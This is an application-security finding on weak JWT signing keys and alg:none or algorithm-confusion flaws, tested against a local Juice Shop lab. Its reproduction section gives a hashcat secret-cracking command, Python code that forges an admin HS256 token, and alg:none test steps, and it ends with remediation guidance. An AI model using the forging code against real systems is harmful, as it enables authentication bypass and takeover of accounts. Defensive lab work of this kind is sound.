# APPSEC-004 — Weak JWT Signing Key & Signature Verification Risks

| Field | Value |
| --- | --- |
| **Severity** | Critical (in vulnerable configurations) |
| **CVSS 3.1** | `9.1` — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` |
| **CWE** | CWE-347: Improper Verification of Cryptographic Signature; CWE-327: Use of a Broken or Risky Cryptographic Algorithm |
| **OWASP 2021** | A07:2021 Identification and Authentication Failures |
| **Target** | OWASP Juice Shop JWT authentication (local lab) / generic HS256 implementations |
| **Auth** | None (forged token) |
| **Status** | Lab methodology |

## Summary

JSON Web Tokens are only as trustworthy as their signing and verification. If an HS256 signing key is weak, hardcoded, or leaked — or if the server accepts `alg: none` or performs algorithm confusion — an unauthenticated attacker can forge a valid token with arbitrary identity or admin claims.

> **Lab boundary:** Juice Shop includes deliberate JWT challenges whose exact secrets and endpoints change between releases. Inspect your local instance's source to confirm the vulnerable configuration before reproducing, and never replay forged tokens against systems outside your own lab.

## Root Cause

Common implementation mistakes:

1. **Weak / hardcoded HMAC secret** — e.g. a dictionary word or a secret committed to source control. Anyone who knows or cracks the secret can sign valid tokens.
2. **Missing algorithm allowlist** — `jwt.verify(token, key)` without specifying `algorithms` can be vulnerable to `alg: none` or RS256→HS256 confusion when the public key is used as an HMAC secret.
3. **Missing claims validation** — ignoring `exp`, `iss`, `aud`, or failing to revoke tokens after logout / password change.

## Reproduction (authorized lab only)

1. Capture a JWT from an authenticated Juice Shop session (`Authorization: Bearer <token>` or `localStorage.token`).
2. Save the token to `jwt.txt` and attempt an offline dictionary attack against the HMAC secret using Hashcat's JWT mode (`16500`):

```bash
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

3. With the recovered lab secret, verify the signature and craft a token with elevated claims only inside your local lab:

```python
import base64, hashlib, hmac, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def sign(header: dict, payload: dict, secret: bytes) -> str:
    signing_input = f"{b64url(json.dumps(header, separators=(',', ':')).encode())}." \
                    f"{b64url(json.dumps(payload, separators=(',', ':')).encode())}"
    sig = hmac.new(secret, signing_input.encode(), hashlib.sha256).digest()
    return f"{signing_input}.{b64url(sig)}"

# ONLY in an authorized lab:
token = sign({"alg": "HS256", "typ": "JWT"}, {"id": 1, "role": "admin"}, b"<lab-secret>")
print(token)
```

4. Send the crafted token to the lab API and observe whether identity/authority claims are honored.
5. Separately test `alg: none` handling (strip the signature, set `{"alg":"none","typ":"JWT"}`) — a secure verifier must reject it.

### Testing tools

- [jwt_tool](https://github.com/ticarpi/jwt_tool) — JWT analysis and controlled lab test cases (`python3 jwt_tool.py <JWT> -C -d wordlist.txt`).
- Hashcat `-m 16500` — offline HMAC secret cracking on captured tokens (compute-limited, offline only).

## Proof of Impact

A forged valid token grants the attacker the identity and privileges encoded in its claims without credentials — potentially full administrative API access. Because verification failures are silent to end users, this often goes undetected until audit logs show impossible claim combinations.

## Remediation

### Secure signing & verification

```js
const jwt = require('jsonwebtoken');

// Secret from secrets manager / env var, >= 256 bits of CSPRNG entropy
const secret = process.env.JWT_SIGNING_KEY;

const payload = jwt.verify(token, secret, {
  algorithms: ['HS256'],      // strict allowlist — never 'none'
  issuer: 'https://api.example.com',
  audience: 'example-web',
  maxAge: '15m',
});
```

For multi-service architectures, prefer asymmetric signing (**RS256 / EdDSA**): the auth service holds the private key, resource services verify with the public key only, and an RS256 public key can never be misused as an HMAC secret when `algorithms` is pinned.

### Defense in depth

- Rotate signing keys on a defined schedule; support `kid`-based key rotation and revoke compromised keys immediately.
- Use short-lived access tokens + rotating refresh tokens with server-side revocation for logout/password reset.
- Never put sensitive data (passwords, secrets, PII) in JWT claims — the payload is only Base64URL-encoded, **not encrypted**.
- Monitor for unusual `alg` values, oversized tokens, and token reuse after logout.

## References

- [RFC 8725 — JSON Web Token Best Current Practices](https://datatracker.ietf.org/doc/html/rfc8725)
- [OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [CWE-347](https://cwe.mitre.org/data/definitions/347.html)
